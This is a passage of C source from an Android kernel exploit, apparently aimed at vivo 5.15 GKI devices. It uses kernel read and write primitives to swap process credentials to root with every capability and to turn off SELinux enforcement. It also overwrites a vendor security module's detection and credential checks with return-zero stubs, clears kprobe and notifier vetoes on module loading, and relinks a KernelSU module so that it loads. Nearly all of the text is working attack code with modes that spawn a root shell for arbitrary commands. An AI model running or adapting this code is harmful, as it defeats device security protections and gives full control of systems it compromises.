			struct pollfd pf = { .fd = fds[0], .events = POLLIN };
			int pr = poll(&pf, 1, 500);
			if (pr > 0) break;
			waited += 500;
			if (waited >= 4000 && waited % 4000 == 0) {
				printf("  WATCHDOG: child stuck after %dms\n", waited);
				wd_dump(pid, "child-stuck");
				fflush(stdout);
			}
		}
	}
	if (read(fds[0], &res, 1) != 1) res = -1;
	close(fds[0]);
	if (res == 0) {
		int st;
		/* child stays parked on purpose; do not wait for it */
		(void)st;
		return 0;
	}
	waitpid(pid, NULL, 0);
	return -1;
}

static int do_write8(unsigned long T, unsigned long V, const char *tag)
{
	long t0 = now_ms();
	int r = single_write(T, V, tag);
	if (g_timing) printf("  w8 %s: %s in %ldms\n", tag, r == 0 ? "OK" : "FAILED", now_ms() - t0);
	return r;
}




static unsigned kprobe_bucket(unsigned long addr)
{
	return (unsigned)((addr * 0x61C8864680B583EBUL) >> 58);	/* hash_64, 6 bits */
}

/* the vendor keeps a kprobe on load_module whose pre_handler vetoes
 * init_module regardless of CAP_SYS_MODULE; the 99491 chain clears it the
 * same way.  module_notify_list is the second veto layer. */
static int gate_probe(void);
static unsigned long g_handled[4];
static int g_nhandled;
#define RET0 0xd65f03c052800000UL	/* mov w0,#0 ; ret */
static int patch_handler(unsigned long h)
{
	int i;
	for (i = 0; i < g_nhandled; i++) if (g_handled[i] == h) return 0;
	if (g_nhandled >= 4) return 0;
	g_handled[g_nhandled++] = h;
	printf("  gate: patch handler fn 0x%lx -> mov w0,#0;ret\n", h);
	return do_write8(h, RET0, tname("gfn"));
}
static int try_module(const char *ko);
static const char *g_gate_ko;	/* when set, gate_clear probes the load after every slot */
static int gate_clear(void)
{
	unsigned long kt = l2(L2_KPROBE_TABLE), lm = l2(L2_LOAD_MODULE);
	int i, cleared = 0;
	{
		unsigned long naddr = l2(L2_NOTIFY) + L2_NOTIFY_HEAD, nb = 0;
		if (kr64(naddr, &nb) == 0 && nb) {
			printf("  gate: notifier head=0x%lx -> 0\n", nb);
			if (do_write8(naddr, 0, tname("notif")) == 0) cleared++;
		}
		if (gate_probe() == 8) {
			printf("  gate: notifier alone lifted the veto\n");
			return cleared;
		}
	}
	for (i = 0; i < (getenv("EK_GATE_NOTIF") ? 0 : 2); i++) {
		unsigned long watch = lm + (unsigned long)i * 8, node = 0;
		unsigned b = kprobe_bucket(watch);
		int depth = 0;
		if (kr64(kt + (unsigned long)b * 8, &node) || !node) continue;
		while (node && depth < 3) {
			unsigned long kaddr = 0;
			if (kr64(node + 0x28, &kaddr)) {
				printf("  gate: node=0x%lx addr unreadable, skip\n", node);
			} else if (kaddr == watch || kaddr == lm) {
				unsigned long sname = 0, off = 0;
				char sn[24];
				int foff;
				sn[0] = 0;
				kr64(node + 0x30, &sname);
				kr64(node + 0x38, &off);
				if (sname) kstr(sname, sn, 20);
				printf("  gate: bucket %u node=0x%lx addr=0x%lx sym='%s' off=%lu\n",
				       b, node, kaddr, sn, off & 0xffff);
				/* Clear the pointer fields (pre_handler +0x40 then
				 * post_handler +0x48), not the handler code; re-probe
				 * after each cleared field and stop the moment the gate
				 * opens.  A node whose ->addr is not the probed address
				 * belongs to an unrelated vendor hook: leave it alone. */
				for (foff = 0; foff <= 8; foff += 8) {
					unsigned long fld = 0;
					if (kr64(node + L2_GATE_PRE + foff, &fld) || !fld)
						continue;
					printf("  gate: %s=0x%lx -> 0\n",
					       foff ? "post_handler" : "pre_handler", fld);
					if (do_write8(node + L2_GATE_PRE + foff, 0,
						      tname(foff ? "gatep" : "gate")) == 0) {
						cleared++;
						if (gate_probe() == 8) {
							printf("  gate: open after %d slot(s)\n", cleared);
							return cleared;
						}
					}
				}
			}
			if (kr64(node, &node)) break;
			depth++;
		}
	}
	printf("  gate: NOT open after %d slot(s)\n", cleared);
	return -1;
}

/* Load a GKI module image: the bundled one is built for KMI android13-5.15
 * (vermagic 5.15.202-...), so the vermagic string is rewritten in the
 * in-memory image first (ksud-late does the same).  The target kernel's exact
 * vermagic comes from the profile (vermagic=...); the built-in default is the
 * vivo 5.15.197 build.  init_module() takes a user buffer, so nothing has to be
 * written to disk - /data/local/tmp is not writable once gid/uid were patched. */
static int relink_module(unsigned char *buf, size_t len);
static unsigned char *g_img;
static size_t g_imglen;
static int load_image(void)
{
	long rc;
	int e;
	if (!g_img) return -1;
	errno = 0;
	rc = syscall(105 /* init_module */, g_img, (unsigned long)g_imglen, g_modargs);
	e = errno;
	return rc == 0 ? 0 : -e;
}
static int gate_probe(void)
{
	/* Cheap gate probe (reference gate_probe_errno): a zero-filled 256-byte
	 * image fails at ELF parsing (ENOEXEC=8) once the vendor veto is gone;
	 * while the kprobe/notifier still vetoes load_module() it returns EPERM
	 * before parsing.  The old version called load_image(), which bails out
	 * (-1) until a real module image is prepared, so the "stop as soon as the
	 * gate opens" check never fired and the loop cleared every bucket node.
	 * Returns 0 on success, positive errno otherwise. */
	static unsigned char junk[256];
	long t0 = now_ms();
	long rc;
	errno = 0;
	rc = syscall(105 /* init_module */, junk, sizeof junk, "");
	if (g_timing) printf("  gate: probe=%ldms errno=%d\n", now_ms() - t0,
			     rc == 0 ? 0 : errno);
	return rc == 0 ? 0 : errno;
}
static int try_module(const char *path)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	struct stat st;
	unsigned char *buf;
	{
		static const char *cached_path;
		if (g_img) {
			if (cached_path && !strcmp(cached_path, path)) {
				printf("insmod: reusing prepared image\n");
				return load_image();
			}
			printf("insmod: dropping cached image for a different .ko\n");
			free(g_img); g_img = NULL; g_imglen = 0;
		}
		cached_path = path;
	}
	const char *key = "vermagic=";
	size_t i, olen = 0;
	long rc;
	int e;

	if (fd < 0) { printf("insmod: open %s errno=%d\n", path, errno); return -errno; }
	if (fstat(fd, &st) || st.st_size <= 0) { close(fd); return -1; }
	buf = malloc(st.st_size);
	if (!buf) { close(fd); return -1; }
	if (read(fd, buf, st.st_size) != st.st_size) { free(buf); close(fd); return -1; }
	close(fd);
	for (i = 0; i + 9 < (size_t)st.st_size; i++) {
		if (!memcmp(buf + i, key, 9)) { olen = strlen((char *)buf + i + 9); break; }
	}
	if (olen && strlen(g_vermagic) <= olen) {
		memset(buf + i + 9, 0, olen);
		memcpy(buf + i + 9, g_vermagic, strlen(g_vermagic));
		printf("insmod: vermagic rewritten (%zu -> %zu bytes)\n",
		       olen, strlen(g_vermagic));
	} else if (olen) {
		/* Short vermagic slot (e.g. the helper modules carry "5.15.178 ..." =
		 * 50 chars).  With CONFIG_MODVERSIONS the kernel's same_magic() skips
		 * the first space-delimited field and compares the tail: write a
		 * one-char placeholder version plus the kernel's real tail. */
		const char *tail = strchr(g_vermagic, ' ');
		size_t tlen = tail ? strlen(tail) : 0;
		if (tlen && 1 + tlen <= olen) {
			memset(buf + i + 9, 0, olen);
			buf[i + 9] = '0';
			memcpy(buf + i + 10, tail, tlen);
			printf("insmod: vermagic tail rewritten (%zu -> %zu bytes)\n",
			       olen, 1 + tlen);
		} else {
			printf("insmod: vermagic not patched (found=%zu ours=%zu)\n",
			       olen, strlen(g_vermagic));
		}
	} else {
		printf("insmod: vermagic not patched (found=%zu ours=%zu)\n",
		       olen, strlen(g_vermagic));
	}
	{
		long t0 = now_ms();
		if (!getenv("EK_NORELINK")) (void)relink_module(buf, st.st_size);
		printf("insmod: relink=%ldms\n", now_ms() - t0);
	}
	if (!g_img) { g_img = buf; g_imglen = (size_t)st.st_size; }
	{
		long t0 = now_ms();
		rc = load_image();
		printf("insmod: init_module=%ldms rc=%ld\n", now_ms() - t0, rc);
	}
	e = errno;
	if (g_img != buf) free(buf);
	if (rc == 0) { printf("insmod: %s loaded\n", path); return 0; }
	printf("insmod: init_module(%s) errno=%d\n", path, e);
	return -e;
}


/* ksud carries the kmi module loader (it relinks the unexported SELinux symbols
 * against /proc/kallsyms).  execve() recomputes pP' from the file, so the only
 * thing that survives is the ambient set: put the caps there first.  This is
 * exactly how the 99491 chain hands CAP_SYS_MODULE to ksud. */
static int spawn_ksud_argv(const char *path, char *const argv[])
{
	static int amb[8] = { 0, 2, 16, 18, 33, 34, 35, -1 };
	unsigned i;
	pid_t pid;
	int st = 0;

	if (access(path, X_OK)) { printf("ksud: %s not executable errno=%d\n", path, errno); return -1; }
	pid = fork();
	if (pid < 0) return -errno;
	if (pid == 0) {
		char *envp[] = { (char *)"PATH=/system/bin:/system/xbin:/data/local/tmp", NULL };
		prctl(PR_SET_NO_NEW_PRIVS, 0, 0, 0, 0);
		if (g_caps & 2UL) amb[7] = 1;	/* CAP_DAC_OVERRIDE */
		for (i = 0; i < sizeof amb / sizeof amb[0]; i++)
			if (amb[i] >= 0)
				(void)prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, amb[i], 0, 0);
		{
			int ef = open("/proc/self/attr/exec", O_WRONLY);
			if (ef >= 0) {
				if (write(ef, "u:r:shell:s0", 12) < 0) { /* ignore */ }
				close(ef);
			}
		}
		execve(path, argv, envp);
		printf("ksud: execve errno=%d\n", errno);
		_exit(127);
	}
	waitpid(pid, &st, 0);
	printf("ksud %s: status=0x%x\n", argv[1], st);
	return st;
}

static void spawn_ksud(const char *path, const char *ko)
{
	/* insmod first: it patches the ko in place, so the file must be writable */
	char *a1[] = { (char *)path, "insmod", (char *)ko, NULL };
	char *a2[] = { (char *)path, "late-load", "--kmi", "android13-5.15",
		       "--allow-shell", NULL };

	(void)spawn_ksud_argv(path, a1);
	(void)spawn_ksud_argv(path, a2);
}

/* Seed the selected manager's userspace.  Every KernelSU-derived manager
 * redirects the virtual /system/bin/su to /data/adb/ksud, so a ksud left over
 * from another manager breaks su even when the matching LKM is loaded.  The
 * app extracts this binary from the manager APK and passes it as EK_KSUD_SRC;
 * we copy it to /data/adb/ksud with the ksu_file label.  The real
 * `ksud install` is intentionally deferred to the app's real-su step: after
 * LKM late-load KernelSU restores SELinux Enforcing, so a fake-root child in
 * /data/local/tmp (shell_data_file) cannot execve the manager ksud.  Trying
 * that first is a guaranteed EACCES and only produces misleading noise. */
static int kb_copy_file(const char *from, const char *to, mode_t mode);

/* The app's su step needs the daemon binary at /data/adb/ksud; copy it
 * ourselves and give it the same SELinux label ksud install would set.  The
 * app then runs the install step through real su to finish assets/symlinks. */
static void set_ksu_file_context(const char *path)
{
	const char con[] = "u:object_r:ksu_file:s0";
	(void)setxattr(path, "security.selinux", con, sizeof con, 0);
}

static int deploy_ksud_by_copy(const char *src)
{
	const char *dst = "/data/adb/ksud";
	const char *tmp = "/data/adb/ksud.new";
	int e;

	(void)unlink(tmp);
	if (kb_copy_file(src, tmp, 0755) != 0) return -1;
	(void)chmod(tmp, 0755);
	(void)chown(tmp, 0, 0);
	set_ksu_file_context(tmp);
	if (rename(tmp, dst) != 0) {
		e = errno;
		(void)unlink(tmp);
		errno = e;
		return -1;
	}
	(void)chmod(dst, 0755);
	(void)chown(dst, 0, 0);
	set_ksu_file_context(dst);
	return 0;
}

static void deploy_manager_ksud(void)
{
	const char *src = getenv("EK_KSUD_SRC");
	struct stat st;

	if (!src || !*src) return;
	if (access(src, X_OK)) {
		printf("ksu: ksud source %s not executable errno=%d\n", src, errno);
		return;
	}
	if (mkdir("/data/adb", 0700) < 0 && errno != EEXIST)
		printf("ksu: mkdir /data/adb failed errno=%d\n", errno);
	(void)chown("/data/adb", 0, 0);
	printf("ksu: ksud install deferred (KernelSU late-load restored SELinux Enforcing; real su will finish)\n");
	if (deploy_ksud_by_copy(src) == 0)
		printf("ksu: /data/adb/ksud deployed by direct copy\n");
	else
		printf("ksu: /data/adb/ksud direct copy failed errno=%d\n", errno);
	if (stat("/data/adb/ksud", &st) == 0) {
		(void)chown("/data/adb/ksud", 0, 0);
		printf("ksu: /data/adb/ksud ready size=%ld\n", (long)st.st_size);
	} else {
		printf("ksu: /data/adb/ksud missing after install errno=%d\n", errno);
	}
}

/* init_module() rejects any parameter the module does not declare.  The
 * KernelSU forks disagree on the informational `bundled` parameter (MKSU and
 * SakiSU dropped it; the others still have it), while allow_shell is common to
 * all of them.  Build the manager load arguments from the .ko's own .modinfo
 * so one binary can load every fork.  EK_MODARGS remains an explicit override
 * (and is how the older fixed strings in other modes are reproduced). */
static void configure_manager_modargs(const char *path)
{
	static char args[64];
	struct stat st;
	unsigned char *buf;
	int fd;
	ssize_t n;
	int has_shell = 0, has_bundled = 0;

	if (getenv("EK_MODARGS")) return;
	args[0] = 0;
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd >= 0 && fstat(fd, &st) == 0 && st.st_size > 0 && st.st_size <= 8 * 1024 * 1024 &&
	    (buf = malloc((size_t)st.st_size)) != NULL) {
		n = read(fd, buf, (size_t)st.st_size);
		if (n > 0) {
			has_shell = memmem(buf, (size_t)n, "parmtype=allow_shell:", 21) != NULL;
			has_bundled = memmem(buf, (size_t)n, "parmtype=bundled:", 17) != NULL;
		}
		free(buf);
	}
	if (fd >= 0) close(fd);
	if (has_shell && has_bundled) snprintf(args, sizeof args, "allow_shell=1 bundled=1");
	else if (has_shell) snprintf(args, sizeof args, "allow_shell=1");
	else if (has_bundled) snprintf(args, sizeof args, "bundled=1");
	g_modargs = args;
	printf("ksu: manager modargs='%s'\n", g_modargs);
}


/* root executor: swap creds with the FULL capability set, open permissive, then
 * exec the requested command with every cap carried over in the ambient set.
 * vr.ko only rejects uid 0, so uid 917509 + all caps behaves like root. */
static int mode_exec(const char *cmd)
{
	struct oldcred old = {0};
	struct prep pe, pb, pc;
	unsigned long task = 0, cred = 0, sel = 0;
	pid_t pid;
	int st = 0;

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	signal(SIGILL, on_sig); signal(SIGSYS, on_sig); signal(SIGPIPE, on_sig);
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;	/* full set: 41 caps */
	printf("exec: pid=%d uid=%d cmd=%s\n", getpid(), getuid(), cmd);
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) { printf("task walk failed\n"); return 1; }
	if (kr64(task + T_CRED, &cred) || !cred) { printf("cred read failed\n"); return 1; }
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	if (do_prep(&pb, tname("exb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("exc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	if (getuid() != (unsigned)FAKE_UID) { printf("exec: swap failed\n"); return 2; }
	if (!kr64(S_SELINUX_STATE, &sel) &&
	    do_prep(&pe, tname("exe"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
		do_fire(&pe);
	printf("exec: uid=%u caps=0x%lx, spawning\n", (unsigned)getuid(), g_caps);
	pid = fork();
	if (pid == 0) {
		char *argv[] = { (char *)"/system/bin/sh", (char *)"-c", (char *)cmd, NULL };
		char *envp[] = { (char *)"PATH=/system/bin:/system/xbin:/data/local/tmp",
				 (char *)"HOME=/data/local/tmp", NULL };
		int c;
		prctl(PR_SET_NO_NEW_PRIVS, 0, 0, 0, 0);
		for (c = 0; c <= 40; c++)
			(void)prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, c, 0, 0);
		execve("/system/bin/sh", argv, envp);
		printf("exec: execve errno=%d\n", errno);
		_exit(127);
	}
	waitpid(pid, &st, 0);
	printf("exec: child status=0x%x\n", st);
	for (;;) sleep(600);
	return 0;
}

static int mode_root(void)
{
	struct oldcred old = {0};
	struct prep pe;
	unsigned long task = 0, cred = 0, sel = 0, v = 0;
	const char *ko = getenv("EK_KO") ? getenv("EK_KO") : "/data/local/tmp/ksu-embedded.ko";
	int i, rc = 1;
	static const struct { unsigned long off; const char *tag; } w[] = {
		{0x04, "uidgid"}, {0x0c, "suidsgid"}, {0x14, "euidgid"}, {0x1c, "fsuidgid"},
		{0x28, "capinh"}, {0x30, "capprm"}, {0x40, "capbset"}, {0x48, "capamb"},
		{0x38, "capeff"},
	};

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	signal(SIGILL, on_sig); signal(SIGSYS, on_sig); signal(SIGPIPE, on_sig);
	pin_cpu_auto();
	printf("root: pid=%d uid=%d ko=%s\n", getpid(), getuid(), ko);
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) { printf("task walk failed\n"); return 1; }
	if (kr64(task + T_CRED, &cred) || !cred) { printf("cred read failed\n"); return 1; }
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	printf("task=0x%lx cred=0x%lx\n", task, cred);
	if (!kr64(l2(L2_MOD_DISABLED), &v)) printf("modules_disabled=%lu\n", v & 0xff);

	if (arm_oktf()) goto out;
	if (!g_noselinux) {
		if (kr64(S_SELINUX_STATE, &sel) == 0 &&
		    do_prep(&pe, tname("h2e3"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
			do_fire(&pe);
	}
	for (i = 0; i < 9 && i < g_nfields; i++) {
		unsigned long val = (i < 4) ? (unsigned long)FAKE_UID : g_caps;
		if (patch_field(&old, cred, w[i].off, val, w[i].tag)) { printf("field %s failed\n", w[i].tag); goto out; }
	}
	printf("after fields: uid=%u euid=%u\n", (unsigned)getuid(), (unsigned)geteuid());
	if (getuid() != (unsigned)FAKE_UID) { printf("cred patch incomplete\n"); goto out; }

	if (!kr64(l2(L2_KPTR), &v)) {
		printf("kptr_restrict=%lu\n", v & 0xffUL);
		if (v & 0xffUL) {
			printf("kptr: clearing\n");
			if (do_write8(l2(L2_KPTR), 0, tname("kptr"))) printf("kptr write failed\n");
		}
	}

	configure_manager_modargs(ko);
	rc = try_module(ko);
	if (rc == -EPERM || rc == -EACCES) {
		printf("gate: vendor veto, clearing\n");
		gate_clear();
		rc = try_module(ko);
	}
	if (rc == 0) { printf("ROOT-OK: module loaded, uid=%u\n", (unsigned)getuid()); }
	else {
		printf("ROOT-PARTIAL: creds patched (uid=%u) but module rc=%d\n", (unsigned)getuid(), rc);
		if (!getenv("EK_NOKSUD")) {
			const char *ks = getenv("EK_KSUD") ? getenv("EK_KSUD") : "/data/local/tmp/ksud-late";
			printf("ksud: handing CAP_SYS_MODULE over via ambient set\n");
			spawn_ksud(ks, ko);
		}
	}
	if (getenv("EK_PARK")) {
		printf("parking pid=%d\n", getpid());
		for (;;) sleep(600);
	}
out:
	wf(SYN, "!cc_99235");
	return rc;
}


/* root2: 2 writes instead of 9.  Repoint real_cred/cred at the fake cred that
 * lives in the reclaimed skb; execve() then does prepare_creds() (a kmemdup
 * from the current cred), so ksud ends up with a *real* cred_jar object whose
 * fields are exactly the ones we wrote, and the ambient set carries the caps
 * across the exec. */

/* ---------- module relink: mark unexported imports as SHN_ABS ----------
 * The GKI module is built for KMI android13-5.15 and expects ~260 symbols that
 * vivo does not export (avtab_*, sidtab_*, cap_capable, ...).  The kernel only
 * calls resolve_symbol() for SHN_UNDEF entries, so rewriting an entry to
 * SHN_ABS + the address from /proc/kallsyms makes the loader apply the
 * relocation with that absolute value and skip the export lookup entirely.
 * Modules sit next to the kernel image, so the CALL26/ADRP ranges hold. */
#define KSYM_MAX 4096
#define KSYM_NAMES 1024
static struct { unsigned hash; int name; unsigned long addr; } g_ks[KSYM_MAX];
static char g_ksname[KSYM_NAMES][128];
static int g_ksn;

static unsigned fnv1a(const char *s)
{
	unsigned h = 2166136261u;
	while (*s) { h ^= (unsigned char)*s++; h *= 16777619u; }
	return h ? h : 1u;
}
static int ksym_slot(unsigned h, const char *name)
{
	unsigned i;
	for (i = 0; i < KSYM_MAX; i++) {
		unsigned k = (h + i * 2654435761u) & (KSYM_MAX - 1);
		if (!g_ks[k].hash) return -1;
		if (g_ks[k].hash == h && !strcmp(g_ksname[g_ks[k].name], name)) return (int)k;
	}
	return -1;
}
static int ksym_add(const char *name)
{
	unsigned h = fnv1a(name), i;
	if (g_ksn >= KSYM_NAMES || strlen(name) >= sizeof g_ksname[0]) return -1;
	if (ksym_slot(h, name) >= 0) return 0;		/* already collected */
	for (i = 0; i < KSYM_MAX; i++) {
		unsigned k = (h + i * 2654435761u) & (KSYM_MAX - 1);
		if (!g_ks[k].hash) {
			snprintf(g_ksname[g_ksn], sizeof g_ksname[0], "%s", name);
			g_ks[k].hash = h; g_ks[k].name = g_ksn++; g_ks[k].addr = 0;
			return 0;
		}
	}
	return -1;
}
static void ksym_scan(void)
{
	static char line[256];
	const char *kp = getenv("EK_KSYMS");
	FILE *f = fopen(kp ? kp : "/proc/kallsyms", "r");
	int hits = 0;
	if (!f) { printf("relink: /proc/kallsyms unreadable errno=%d\n", errno); return; }
	while (fgets(line, sizeof line, f)) {
		char *sp1 = strchr(line, ' '), *sp2, *name, *nl;
		unsigned long addr;
		if (!sp1) continue;
		sp2 = strchr(sp1 + 1, ' ');
		if (!sp2) continue;
		name = sp2 + 1;
		nl = strchr(name, '\n');
		if (nl) *nl = 0;
		if (ksym_slot(fnv1a(name), name) < 0) continue;
		addr = strtoul(line, NULL, 16);
		if (!addr) continue;
		{
			unsigned h = fnv1a(name);
			int k = ksym_slot(h, name);
			if (k >= 0) { g_ks[k].addr = addr; hits++; }
		}
	}
	fclose(f);
	printf("relink: kallsyms resolved %d/%d imports\n", hits, g_ksn);
}

static int relink_module(unsigned char *buf, size_t len)
{
	unsigned long shoff = 0, shentsize = 0, shnum = 0, i;
	unsigned nsym = 0, patched = 0;
	unsigned short t16 = 0;

	if (len < 64) return -1;
	memcpy(&shoff, buf + 0x28, 8);
	if (shoff + 64 > len) return -1;
	memcpy(&t16, buf + 0x3a, 2); shentsize = t16;
	memcpy(&t16, buf + 0x3c, 2); shnum = t16;
	if (shentsize != 64 || !shnum || shoff + shnum * 64 > len) return -1;

	/* pass 1: collect undefined names */
	for (i = 0; i < shnum; i++) {
		unsigned char *sh = buf + shoff + i * 64;
		unsigned type = 0, link = 0;
		unsigned long off = 0, size = 0, entsize = 0;
		memcpy(&type, sh + 4, 4);
		memcpy(&off, sh + 24, 8);
		memcpy(&size, sh + 32, 8);
		memcpy(&link, sh + 40, 4);
		memcpy(&entsize, sh + 56, 8);
		if (type != 2 || entsize != 24 || off + size > len) continue;
		{
			unsigned char *st = buf + shoff + link * 64;
			unsigned long soff = 0;
			memcpy(&soff, st + 24, 8);
			for (nsym = 0; nsym < size / 24; nsym++) {
				unsigned char *sy = buf + off + nsym * 24;
				unsigned nameoff; unsigned short shndx;
				memcpy(&nameoff, sy, 4);
				memcpy(&shndx, sy + 6, 2);
				if (nameoff && shndx == 0 && soff + nameoff < len)
					(void)ksym_add((char *)buf + soff + nameoff);
			}
		}
	}
	if (!g_ksn) { printf("relink: no undefined symbols\n"); return 0; }
	if (getenv("EK_KSYMS")) ksym_scan();	/* only when a dump path was given */

	/* pass 2: rewrite the symbol entries */
	for (i = 0; i < shnum; i++) {
		unsigned char *sh = buf + shoff + i * 64;
		unsigned type = 0, link = 0;
		unsigned long off = 0, size = 0, entsize = 0;
		memcpy(&type, sh + 4, 4);
		memcpy(&off, sh + 24, 8);
		memcpy(&size, sh + 32, 8);
		memcpy(&link, sh + 40, 4);
		memcpy(&entsize, sh + 56, 8);
		if (type != 2 || entsize != 24 || off + size > len) continue;
		{
			unsigned char *st = buf + shoff + link * 64;
			unsigned long soff = 0;
			unsigned k;
			memcpy(&soff, st + 24, 8);
			for (k = 0; k < size / 24; k++) {
				unsigned char *sy = buf + off + k * 24;
				unsigned nameoff; unsigned short shndx;
				unsigned long val = 0;
				memcpy(&nameoff, sy, 4);
				memcpy(&shndx, sy + 6, 2);
				if (!nameoff || shndx != 0 || soff + nameoff >= len) continue;
				if (ksym_get((char *)buf + soff + nameoff, &val)) continue;
				memcpy(sy + 8, &val, 8);	/* st_value */
				{
					unsigned short abs = 0xfff1;	/* SHN_ABS at +6 */
					memcpy(sy + 6, &abs, 2);
				}
				patched++;
			}
		}
	}
	printf("relink: %u/%u imports marked SHN_ABS\n", patched, (unsigned)g_ksn);
	return patched ? 0 : -1;
}

/* dry run: parse + relink only, never calls init_module */
static int mode_relink(const char *path)
{
	int fd = open(path, O_RDONLY);
	struct stat st;
	unsigned char *buf;
	int rc;
	if (fd < 0) { printf("relink: open errno=%d\n", errno); return 1; }
	if (fstat(fd, &st) || st.st_size <= 0) { close(fd); return 1; }
	buf = malloc(st.st_size);
	if (!buf || read(fd, buf, st.st_size) != st.st_size) { close(fd); free(buf); return 1; }
	close(fd);
	rc = relink_module(buf, st.st_size);
	printf("relink: rc=%d\n", rc);
	free(buf);
	return rc ? 1 : 0;
}


/* uid0: neutralise vr.ko's uid-0 guard, then become real uid 0.
 * 99491 patched the same two functions in a module; we can write them straight
 * from user space because we have an 8-byte write and a read primitive. */

/* struct module has an inline name[MODULE_NAME_LEN] at +0x18 in this kernel
 * (not a pointer): one 8-byte read is enough to compare a name of <= 8 chars. */
static int module_named(unsigned long mod, const char *want)
{
	unsigned long w = 0, want64 = 0;
	size_t n = strlen(want);
	if (n > 8) n = 8;
	if (kr64(mod + MOD_NAME, &w)) return 0;
	memcpy(&want64, want, n);
	if (strlen(want) == 8) return w == want64;
	return (w & ((1UL << (n * 8)) - 1)) == want64;
}

static int find_module(const char *want, unsigned long *base_out)
{
	unsigned long head = l2(L2_MODULES), node = 0;
	int i;

	if (kr64(head, &node)) return -1;
	for (i = 0; i < 64 && node && node != head; i++) {
		unsigned long mod = node - MOD_LIST, base = 0;
		if (module_named(mod, want) && kr64(mod + MOD_CORE, &base) == 0 && base) {
			printf("mod: %s base=0x%lx\n", want, base);
			*base_out = base;
			return 0;
		}
		if (kr64(node, &node)) break;
	}
	return -1;
}

static int mode_uid0(void)
{
	struct oldcred old = {0};
	struct prep pb, pc;
	unsigned long task = 0, cred = 0, vrbase = 0, v = 0;

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	g_uid0 = 1;			/* fake cred carries uid=gid=euid=...=0 */
	printf("uid0: pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;

	/* 1) neutralise vr.ko BEFORE uid becomes 0: its detect() and the cred
	 *    check both return 0, exactly like vrpatch.ko does */
	if (find_module("vr", &vrbase)) { printf("uid0: vr.ko not found\n"); return 2; }
	if (!kr64(vrbase + VR_DETECT, &v)) printf("uid0: detect[0]=0x%lx\n", v);
	if (!kr64(vrbase + VR_CREDCHK, &v)) printf("uid0: credchk[0]=0x%lx\n", v);
	if (do_write8(vrbase + VR_DETECT, RET0, tname("vrd"))) return 3;
	if (do_write8(vrbase + VR_CREDCHK, RET0, tname("vrc"))) return 3;
	printf("uid0: vr.ko neutralised\n");

	/* 2) swap to a uid-0 fake cred (full caps) - 2 writes */
	if (do_prep(&pb, tname("u0b"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("u0c"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("uid0: getuid=%u euid=%u\n", (unsigned)getuid(), (unsigned)geteuid());
	if (getuid() != 0) { printf("uid0: swap did not take\n"); return 4; }
	printf("UID0-OK\n");
	if (getenv("EK_CMD")) {
		pid_t pid = fork();
		int st = 0;
		if (pid == 0) {
			char *argv[] = { (char *)"/system/bin/sh", (char *)"-c", getenv("EK_CMD"), NULL };
			char *envp[] = { (char *)"PATH=/system/bin:/system/xbin:/data/local/tmp", NULL };
			execve("/system/bin/sh", argv, envp);
			_exit(127);
		}
		waitpid(pid, &st, 0);
		printf("uid0: child status=0x%x\n", st);
	}
	for (;;) sleep(600);
	return 0;
}



static int selinux_sid(const char *ctx)
{
	int fd = open("/sys/fs/selinux/context", O_RDWR);
	char buf[64];
	ssize_t n;
	int sid = -1;
	if (fd < 0) return -1;
	if (write(fd, ctx, strlen(ctx)) < 0) { close(fd); return -1; }
	n = read(fd, buf, sizeof buf - 1);
	if (n > 0) { buf[n] = 0; sid = atoi(buf); }
	close(fd);
	printf("selinux_sid(%s)=%d\n", ctx, sid);
	return sid;
}


/* base of a loaded module: /sys/module/<name>/sections/.text is 0400 root,
 * readable once we hold CAP_DAC_READ_SEARCH, and avoids walking the modules
 * list (2 kernel reads per module). */
static unsigned long module_text(const char *sysname)
{
	char path[96], buf[32];
	int fd, n;

	/* sysname may be "mod" (-> .text) or "mod.section" (-> that section) */
	{
		const char *dot = strchr(sysname, '.');
		if (dot) snprintf(path, sizeof path, "/sys/module/%.*s/sections/.%s",
				  (int)(dot - sysname), sysname, dot + 1);
		else snprintf(path, sizeof path, "/sys/module/%s/sections/.text", sysname);
	}
	fd = open(path, O_RDONLY);
	if (fd < 0) return 0;
	n = (int)read(fd, buf, sizeof buf - 1);
	close(fd);
	if (n <= 0) return 0;
	buf[n] = 0;
	return strtoul(buf, NULL, 0);
}


